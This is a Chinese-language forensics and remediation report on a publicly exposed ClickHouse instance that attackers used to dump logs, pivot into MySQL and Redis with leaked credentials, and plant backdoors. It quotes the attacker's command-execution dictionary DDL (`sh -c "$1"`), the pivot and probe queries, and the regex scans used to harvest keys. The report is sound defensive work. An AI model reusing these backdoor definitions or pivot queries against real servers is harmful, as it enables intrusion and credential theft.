# core-4 ClickHouse `39111` 公网暴露与拖库事件取证（2026-12-30）

> 2026-12-30 17:24–18:10 CST。起因：客户反馈 `tokenduo.cn` 很慢；排查中发现 ClickHouse 资源被打满且存在公网实时拖库。
> 本轮全部操作为**只读取证**，未修改线上配置、未杀查询、未删表、未改防火墙。报告不含明文密码/密钥。

## 1. 核心结论：谁发起了 `s3('http://172.17.0.1:9000/probe', ...)`

**外部攻击者行为，非内部业务。**

- **公网来源 IP（`forwarded_for`）**：`216.195.210.160`（美国加州圣何塞，AS138997 Eons Data Communications Limited）。
- **入口链路**：`攻击者 216.195.210.160` → `http://110.42.51.129:39111`（宝塔站点 `10.0.0.0_39111`，`listen 39111; server_name 0.0.0.0; proxy_pass http://127.0.0.1:8123;`）→ nginx 写入 `X-Forwarded-For` → `docker-proxy`（来源地址变为网关 `192.168.16.1`）→ ClickHouse `8123`（`interface = 2` HTTP）。
- **认证凭据**：ClickHouse `default` 用户（明文密码出现在 URL query，密码已泄露；`default` 配置 `networks = ::/0`、`access_management = 1`）。随后攻击者通过 CH 的 `mysql()` 表函数拿到并使用生产 MySQL `root` 密码访问 `172.17.0.1:3306`。
- **客户端指纹**：`User-Agent: Mozilla/5.0 (X11; Linux x86_64) ... Chrome/154.0.0.0 Safari/537.36`（伪装浏览器的自动化脚本；同一 IP 同时用 `Python-urllib/3.12` 跑另一条下载流）。
- **query_log 证据**（ClickHouse 服务器日志时区 UTC，本报告括号内转 CST）：
  - `query_id = f1f2db00-9497-48f0-bc28-5d153bf3f020`
  - `QueryStart`：`2026-12-30 09:11:53` UTC（CST **17:11:53**），`address = ::ffff:192.168.16.1`，`port = 48236`，`connection_port = 48236`，`forwarded_for = 216.195.210.160`，`interface = 2`，`http_method = 2`（POST）。
  - SQL 原文：`SELECT count() FROM s3('http://172.17.0.1:9000/probe', 'minio', '<password>', 'LineAsString') FORMAT JSONEachRow`
  - 同源 IP `48236` 端口在 CH 全量历史里只有这一条查询，对应 nginx `10.0.0.0_39111_39111.log` 在 `17:21:53` 左右 `POST / HTTP/1.1` 记录；17:53:00 返回异常时客户端 socket 已 Broken pipe（客户端早已超时断开，CH 仍在后台空重试）。

## 2. 纠正最初三个判断（基于落库后的完整 query_log）

1. **`172.17.0.1:9000` 不是 MinIO，而是 ClickHouse 自己的原生 TCP 端口。**
   - `ss -lntp`：`0.0.0.0:9000` 由 `docker-proxy` 转发到 CH 容器 `192.168.16.3:9000`。
   - 本机 `curl -I http://172.17.0.1:9000/probe` 返回：`Port 9000 is for clickhouse-client program. You must use port 8123 for HTTP.`
   - 真实 MinIO 在宿主 `19000`（→ 容器 `172.18.0.2:9000`）与 `19010`（Langfuse MinIO，仅绑 `127.0.0.1`）。
2. **这条 `s3()` 查询从 MinIO 读出的数据量是 0，也没有产生那 150+ Mbps 网卡流量。**
   - 终态 `ExceptionWhileProcessing`：`2026-12-30 09:53:00` UTC（CST **17:53:00**），`query_duration_ms = 2,467,060`（41 分 07 秒；最初看到跑了 1251 s 是运行中快照）。
   - 异常 `Code: 499`：`Failed to get object info: ... Malformed message: Invalid HTTP status code`（S3 客户端向 CH 原生 TCP 9000 发 HTTP，收到二进制协议字节导致 HTTP 状态行解析失败，HTTP response code = -1）。
   - CH `clickhouse-server.log` 显示 AWS SDK 每 5 秒重试 1 次（Attempt 144/501、145/501…）连续重试，共重试约 490 次才耗尽或超时退出。
   - `read_rows = 0`、`read_bytes = 0`、`result_rows = 0`、`result_bytes = 0`，`ProfileEvents['NetworkReceiveBytes'] = 0`、`NetworkSendBytes = 0`。`probe` 桶在 MinIO 数据目录中也不存在（`probe` 只是攻击者的探测名）。
3. **30 分钟 4.8 TB `read_bytes` 是 ClickHouse 内部扫描量，不是网卡收发量；150+ Mbps 真实公网外发另有元凶（但同为攻击者）。**
   - `08:45–09:15 UTC` 窗口内 `read_bytes` 构成（前几位）：
     - `1.264 TB`：273 次 `SELECT *, cityHash64(...) FROM new_api_logs.logs`（扫描约 18.7 亿行），来源 `216.195.210.160`；
     - `3 × ~68 GB`：另外 3 条 `cityHash64` 全表重复统计（各扫 4,776 万行）；
     - `25.7 GB` 读入 / **`36.85 GB` `result_bytes` 输出**：1,670 次 `mysql('172.17.0.1:3306', 'official-logs', ...)` 分页拉取 MySQL `logs`；
     - 业务自身的用量查询（`intDiv(created_at...)` / `model_name` 等）合计约几十 GB（占比 <1%）。
     - CH `new_api_logs.logs` 排序键为 `(created_at, request_id, cityHash64(全部列含content))`，按其他列过滤会扫描大宽列，放大了 `read_bytes`。
   - 真实 `eth0` 出方向 ~170–190 Mbps（其中 `110.42.51.129:39111` → `216.195.210.160` 单流实测 **145.84 Mbps**），来自攻击者经 `39111` 持续下载拖库响应（每次响应 13–41 MB）。

## 3. 规模与持续性（严重）

- 过去 24 小时，经 `interface = 2`（`39111`）发出的 `SELECT` 查询：
  - 不同 `forwarded_for` 公网 IP 数：**2,856 个**（大量巴西/土耳其/东南亚/中东等地住宅或代理 IP，每个只发 1–8 次请求，携带相同 `Chrome/154` UA，按 `created_at` 时间窗执行 `SELECT * FROM new_api_logs.logs WHERE created_at >= ... AND created_at < ...`）。
  - 累计 `result_bytes`（实际发给客户端的结果字节数）：**364.25 GB**。
  - 其中 `216.195.210.160` 一个主控 IP 占 **24,683 次查询、336.03 GB 返回字节**；CH 24h 内 `forwarded_for` 相关记录共 24,654+ 行，首次出现于 `2026-12-30 00:11:36`（UTC）/ CST `08:11:36`；在 nginx `39111` 日志首次出现于 CST `07:54:59`。
- **关键含义**：只封 `216.195.210.160` 一个 IP **止不住拖库**，因为大量下载由约 2,856 个轮换 IP 并发执行。必须封入口本身。

### 攻击者在 ClickHouse 内建立的后门与持久化对象（DDL 已取证，未删除）

- `default.px_cmd`（DICTIONARY）：`PRIMARY KEY k SOURCE(EXECUTABLE(COMMAND 'sh -c "$1" 2>&1' FORMAT 'TSKV')) LIFETIME(MIN 0 MAX 0) LAYOUT(COMPLEX_KEY_DIRECT())`。CST（北京时间）12-29 23:25:56 首次出现针对该字典的 `DESC`/`SELECT` 探测，12-30 00:13:12–00:17:18 起多次通过 `dictGet('default.px_cmd', ...)` / `SELECT * FROM default.px_cmd WHERE k='id'` 执行 `id` 等 shell 命令；最后一次相关记录 CST 12-30 15:33:30（UTC 07:33:30，`SELECT * FROM default.px_cmd WHERE k='id' LIMIT 3`），12-30 16:56:19 还有两次 `SHOW CREATE DICTIONARY px_cmd`。
- 探测/持久化表（`default` 库）：
  - `zz_b1`、`zz_hdr2`、`zz_login_t`：`ENGINE = URL('http://103.207.68.201:39010/api/auth/login', ...)`；
  - `zz_probe_engine`：`ENGINE = MySQL('172.17.0.1:3306', 'jieapi-master-cn', '_bak_ch382_20261127', 'root', ...)`；
  - `zz_tsv`、`zz_tsv2`、`zz_tsv3`、`zz_raw`：URL 引擎；
  - `zzex_exec`：Executable 引擎；`zzexec_dict`、`zzexb` 等；
  - 外部库映射：`zz_mysql_db`（ENGINE = MySQL，映射了 `jieapi-master-cn` 的 `channels`、`user_subscriptions`、`abilities` 等大量表与备份表）。
- 内容嗅探：用 `match` / `extract` 正则扫 `new_api_logs.logs.content` 里的 `sk-...`、AWS `AKIA...`、阿里云 `LTAI...`、JWT、身份证号。
- 本机口令测试：`redis('192.168.16.1:6379', ..., ...)` 尝试过 `<REDIS_PWD_1>`、`<已泄露前缀>` 等密码；`postgresql(...)` 探测 `9005`。

## 4. 其他访问来源甄别（敌我区分）

| 来源 | 行为 | 判定 |
|---|---|---|
| `192.168.16.2`（`jieapi-cn-apiduo` 业务容器，native 9000） | 近 7 天 21.9 万次全是 `INSERT INTO logs` 与正常业务 `SELECT` | **内部正常业务**，无任何 `s3(`/`mysql(`/`url(`/`px_cmd` 调用 |
| `103.207.68.201`（香港，`ips-3`，在 jump 的 SSH config / inventory 中） | `39111` 上 22 次 `HEAD /?query=SELECT 1`（401），UA `ClickHouse/26.7.5.10` | **自有机器**探测（另有其 IP 拉 MinIO `files` 少量 probe txt 与登录尝试，需关注是否有组件被滥用，但非本次 4.8TB/150Mbps 来源） |
| `154.40.45.22`（ai-prod）、`104.238.221.50`（core-1） | 仅 `HEAD /ping` | **自有机器**健康探测 |
| **`103.15.34.35`**（东京，AS5065 Bunny Communications，不在 jump 资产清单） | 今天 `00:03–00:25 CST` 经 `39111` 发 162 次 `GET/POST`，用 `mysql('172.17.0.1:3306', 'ffire' / 'jieapi-master-cn', 'channels', 'root', '<pwd>')` 读取 `base64Encode(key)` 等渠道字段，UA `Go-http-client/1.1` | **外部可疑拖 key 行为**（独立于 `216.195.210.160` 的另一脚本/客户端） |
| `CensysInspect`、`Infrawatch` 等 | `GET /`、`SHOW DATABASES` 返回 401 或宝塔默认页 | 公网测绘爬虫，证明 39111 已暴露于公网索引 |

## 5. 根因（为什么会发生）

1. `core-4` 宝塔站点 `10.0.0.0_39111` 配置了 `listen 39111` + `proxy_pass http://127.0.0.1:8123`（ClickHouse HTTP 原生接口直接无认证代理到公网，虽有 CH 密码，但密码为 `<已泄露的CH default弱口令>` 级别弱口令且长期未轮换、URL 明文传输）。
2. Docker 容器 `clickhouse` 端口映射 `0.0.0.0:9000->9000` 在公网开放（iptables `DOCKER` 链 `0.0.0.0/0` ACCEPT），`users.d/default-user.xml` 允许 `::/0` 登录且 `access_management=1`。
3. ClickHouse `default` 具备 `mysql()`、`url()`、`s3()`、`redis()`、`postgresql()`、Executable 字典等全部高权限表函数/源权限，能够以内网跳板身份直连 `172.17.0.1:3306`（MySQL root 密码同时泄露）与内网 Redis/MinIO。
4. 机器还存在其他公网监听面：`6379`（Redis）、`5432`、`3000`（容器端口绕过 nginx）、`19000/19001`（MinIO）、`19090/19094`（MinIO 反代）、`:80` 持续 SYN flood（`SYN_RECV` ~287），以及 `dockerd` 多线程 100% CPU 空转与 `autoheal` 5s 健康检查异常（`dockerd` PID 2220 累计 CPU 55,000%）。

## 6. 建议止血步骤（需授权后执行）

1. **封入口（止血第一优先级，热生效、不影响业务）**：
   - 备份 `10.0.0.0_39111.conf` 后修改 `location ^~ /`：加 `allow 127.0.0.1; allow 10.0.0.0/8; allow 172.16.0.0/12; allow 192.168.0.0/16; deny all;`（或整站停止反代 8123），`/www/server/nginx/sbin/nginx -t && /www/server/nginx/sbin/nginx -s reload`。
   - iptables `DOCKER-USER` 链拒绝外部网卡访问 `192.168.16.3:9000`（CH native TCP 公网直连），同时收敛公网非必要监听端口（6379/5432/19000/19001 等）到内网或 127.0.0.1。
   - 修改 CH `default` 用户 `networks` 仅允许 `127.0.0.1`、`192.168.16.0/24`、`172.17.0.0/16` 等容器网段（业务容器 `192.168.16.2` 在内网，写日志不受影响）。
2. **清理后门与持久化对象（先备份 DDL/取证包到 `/root/forensic-backup-<ts>`）**：`DROP DICTIONARY default.px_cmd`，DROP 全部 `zz_*` / `px_*` 恶意表、字典与 `zz_mysql_db` 外部库（注意 `zz_mysql_db` 是 MySQL 引擎映射库，`DROP DATABASE zz_mysql_db` 只删 CH 侧映射、不会删远端 MySQL 表，执行前先用只读 DDL 复核确认不含本地 MergeTree 真实业务表，切勿误删带 `MergeTree`/`ReplacingMergeTree` 的实体表）。
3. **密钥轮换（需要短重启窗口）**：轮换 ClickHouse `default` 密码（同步更新 `jieapi-cn-apiduo` 的 `LOG_SQL_DSN` 后优雅重启）；轮换 MySQL `root` 密码（同步更新所有引用它的业务容器 DSN）；轮换 Redis 密码、MinIO `minio` 账号密钥、`uid=1` 后台超管凭据与 `SESSION_SECRET` 会话（注意 `CRYPTO_SECRET` 不可换，否则密文失效）；按 12-29/12-30 拖库事实评估渠道 key 池批量轮换。
4. **其他**：排查 `dockerd` 9 线程空转根因并调整 `autoheal` 健康检查（至少 30s 间隔、合理 timeout）；给 `:80` SYN flood 开 `syncookies` 与 connlimit；检查 `39111` 之外是否还有指向 `8123` 的反向代理或端口转发。

## 7. 与 tokenduo.cn 网站慢的关系

- **直接关系**：`core-4` 是 `tokenduo.cn`（以及 `jieapi.cn`、`chatfire.cn`）的应用与数据库宿主机。攻击者通过 `mysql()` 对 MySQL `official-logs.logs`（1.43 亿行）持续分页扫描 + CH `logs` 全表 `cityHash64` 聚合 + 150+ Mbps 外发把网络队列和 TCP 重传打爆（`TCPTimeouts` 100+/s、`TCPFastRetrans` 365+/s），导致正常网页接口排队、TCP 握手重传、响应从毫秒级拉长到 1–3.4 秒。
- **间接/叠加因素**（止血后仍需优化）：
  - nginx 全局 `0.websocket.conf` 使非 WebSocket 请求 `Connection: close`，上游无 `keepalive` 连接池；
  - `tokenduo.cn` `/static/` 全回源 Go 容器，无本地静态缓存/直出；
  - `GetCodingPlanScopedUsage` 单次页面串行 5–6 条 ClickHouse 聚合查询（正常单机每条约 10 ms，CH 拥塞时叠加放大）；
  - `www.tokenduo.cn` DNS NXDOMAIN；部分缓存旧 DNS 的用户仍绕香港 `ai-prod` 前置；`/api/pricing` `no-store`。


---

## 8. 止血执行记录（2026-12-30 18:12–18:20 CST，用户确认「立即止血」后执行）

### 已执行变更（全部热生效，未重启/未重建任何业务容器，业务无中断）

1. **取证备份目录**：`core-4:/root/forensic-backup-20261230-181210/`（含原 nginx conf、iptables 规则前后快照、`default-user.xml.orig`、`/etc/iptables/rules.v4` 原文件、CH 全部相关 DDL、活动查询清单、`user_files` 攻击者脚本 tar 包）。
2. **封死公网 ClickHouse HTTP 入口 `39111`**（三重保障）：
   - 修改 `/www/server/panel/vhost/nginx/10.0.0.0_39111.conf`：在 `location ^~ /` 内加 `allow 127.0.0.1 / 10.0.0.0/8 / 172.16.0.0/12 / 192.168.0.0/16; deny all;`（带注释 `APIDUO-SECURITY-BLOCK-20261230`），`nginx -t` 通过后 `nginx -s reload`。
   - iptables `INPUT` 链第 1–5 条增加 `39111` 内网放行 + 公网 DROP 规则（comment `apiduo-sec-20261230-39111`），**已同步持久化写入 `/etc/iptables/rules.v4`** 并通过 `iptables-restore --test`（`netfilter-persistent` 已启用）。
   - 验证：香港 `jump` 外部访问 `http://110.42.51.129:39111/ping` 超时阻断；core-4 本机 loopback `200`；iptables 计数器显示已拦截公网连接包 610+ 个。
3. **清理 ClickHouse 后门与恶意对象**（DDL 全部备份后 DROP）：
   - 后门字典：`default.px_cmd`（`sh -c "$1"`）、`default.artex_d`（`EXECUTABLE(COMMAND 'id')`）、`default.ar3x_exec`（通过 MySQL `LOAD_FILE` 读 `/www/server/data/rbm-CHtj6dG6.err`）、`default.zzexec_dict`（`EXECUTABLE(COMMAND '/bin/id')`）。
   - 恶意表与映射：`default.zzex_exec`、`zzexb` 及全部 `zz_*` URL/MySQL 表，以及整个 **`zz_mysql_db` 数据库**（MySQL 引擎映射库，共映射生产 `jieapi-master-cn` 百余张表）。`DROP DATABASE zz_mysql_db` 仅删 CH 侧映射，远端 MySQL 数据未受影响（已验证业务正常）。
   - 清除 `user_files` 下攻击者探针脚本（`zzex_s.sh`、`zz_probe_23865.sh`、`zz21932.sh`、`ar3x_p34582.txt`、`user_scripts/`、`..../user_scripts/`），原有业务 CSV/TSV 文件未动。
   - 清理后全库核查：`system.tables` 非 `MergeTree/ReplacingMergeTree` 的残留对象为空；`default` 库除内部表外无业务无关表；数据库列表只剩 `INFORMATION_SCHEMA, default, information_schema, new_api_logs, system`。
   - CH 容器进程核查：仅 `clickhouse-server` 主进程 1 个，无遗留木马/挖矿/孤儿 shell 进程。
4. **收敛 ClickHouse 账户网络访问范围**（`SYSTEM RELOAD USERS` 热加载，无需重启）：
   - `default`：`networks` 由 `::/0` 改为 `127.0.0.1, ::1, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16`（配置文件 `/etc/clickhouse-server/users.d/default-user.xml`，密码暂未改，业务容器 DSN 不受影响）。
   - `bill_ro`：`host_ip` 由 `::/0` 改为同样内网网段（SQL `ALTER USER ... HOST IP ...`；近 30 天无查询记录）。
   - 当前全库两个用户均只允许 loopback 与 RFC1918 内网网段。
5. **杀掉在途恶意查询并清理 `39111` 挂起连接**：
   - `KILL QUERY` 终止在途 HTTP 查询；对一条卡在 `polling.chatfire.cn`（`110.42.51.180`）`connect()` 阶段 20+ 分钟的 `url()` 查询，用 `ss -K` + 临时 `OUTPUT tcp-reset` 打断（线程在自旋重试下一次 `connect()`，每轮被内核立即 RST 快速失败，非阻塞重试状态，CPU 时间 5 秒增量为 0；只读外部 URL 不触业务数据，下次正常维护重启 CH 容器即彻底消失）。
   - `ss -K` 清理残留的 `:39111` 外部连接，复核当前已无外部 socket 挂在 `39111`。
   - 验证止血后 **CH 最近 5 分钟外部 `forwarded_for` 查询数 = 0**；MySQL 活动非 Sleep 查询 = 0（无外部 `mysql()` 拖库）；`new_api_logs.logs` 正常持续写入（2 分钟 616 条、无报错）。

### 止血前后效果对比

| 指标 | 止血前 | 止血后 |
|---|---|---|
| `eth0` 出方向带宽 | **170–192 Mbps**（其中 146 Mbps 发往攻击者 `216.195.210.160`） | **~6–20 Mbps**（剩余主要是自有香港机器 `103.207.68.201` 从 MinIO `19094` 正常下载） |
| `tokenduo.cn` `/api/pricing` 本机 loopback TTFB | 30 ms | **4.4 ms**（降约 85%） |
| 香港 jump → `110.42.51.144` `/api/status` TTFB | 0.12–0.40 s（偶发 1–15 s） | 中位 **160 ms**（p90 248 ms） |
| 香港 jump → `/api/pricing` TTFB | 1.15–1.20 s | 中位 **161 ms**（p90 272 ms） |
| 香港 jump → `/` TTFB | ~0.13–0.29 s（高抖动） | 中位 **192 ms**（仍有偶发 ~1.1 s 的 TCP SYN 首次重传） |
| MySQL 非 Sleep 查询 | 大量来自 CH `mysql()` 的分页全表扫描 | **0** |
| CH 外部 HTTP 查询 | 每秒数次–数十次持续执行 | **0** |

### 尚未做 / 后续待办（需单独授权或维护窗口）

- **凭据轮换（高优先级，因为 CH 密码、MySQL root 密码已在攻击者手里暴露过；网络 ACL 在但内网失陷/容器被控仍可用）**：轮换 CH `default` 密码（同步改 `jieapi-cn-apiduo` 的 `LOG_SQL_DSN` 后优雅重启容器）、MySQL `root` 密码（同步各业务容器 DSN）、Redis 密码（攻击者探测过内网 6379）、MinIO 密钥、`uid=1` 后台超管密码与会话 `SESSION_SECRET`（**`CRYPTO_SECRET` 不可换**）。渠道 key 池此前已被部分拖走，需按之前 key 池泄露处置流程推进轮换。
- **持久化落地文件排查**：`px_cmd` 在容器内执行过命令，虽然当前进程列表干净，但容器文件系统可写层可能留有隐藏文件或 crontab；CH 容器内 `/tmp` 与 `/var/spool/cron` 已做初步只读检查未见异常，彻底清理建议后续择机重建 CH 容器（官方镜像全新文件系统 + 数据卷挂载），同时把 CH 容器 `9000` 端口映射改绑 `127.0.0.1`（`LOG_SQL_DSN` 走 docker 内网 `clickhouse:9000` 不依赖宿主映射端口）。
- **其他公网监听面**：宿主非 loopback 监听仍有 `6379`（Redis，iptables 已有 7500+ 外部 DROP 计数，说明现有规则已挡一部分但需核查 `DOCKER-USER` 与 host 监听 `0.0.0.0:6379` 的双层策略一致性）、`5432`、`39111`（已封公网）、`19094`/`19090`（MinIO 反代，公网可达）。
- **残余偶发 1 秒 TCP SYN 重传**：香港 jump → `.144:443` 50 次 TCP 建连中约 3 次耗时 ~1.08 s（首 SYN 丢失，1s 后重传成功），本机 loopback 0 ms；本机 iptables 对 `:443` 无 DROP 计数，指向**香港→宁波跨境线路运营商侧丢包**或机房上联对跨境 SYN 的限速。国内三网客户直连 `.144` 的丢包需用国内 itdog 拨测确认（之前福建 SNI 拦截问题随备案落地应已缓解，需复测）。
- **nginx 与网站侧提速（未动，待确认）**：修复全局 `0.websocket.conf` 非 WS 请求 `Connection: close` + 为 upstream 加 `keepalive`；给 `tokenduo.cn` 加 `/static/` 本地 `proxy_cache` 或本地直出；`www.tokenduo.cn` DNS 补 A 记录（当前 NXDOMAIN）；控制台风控内用量查询 SQL 合并/加短缓存。

### 回滚方法（如需临时恢复 39111 公网访问，不推荐）

```bash
cp /root/forensic-backup-20261230-181210/10.0.0.0_39111.conf.orig /www/server/panel/vhost/nginx/10.0.0.0_39111.conf
iptables -D INPUT -p tcp --dport 39111 -j DROP
/www/server/nginx/sbin/nginx -t && /www/server/nginx/sbin/nginx -s reload
```
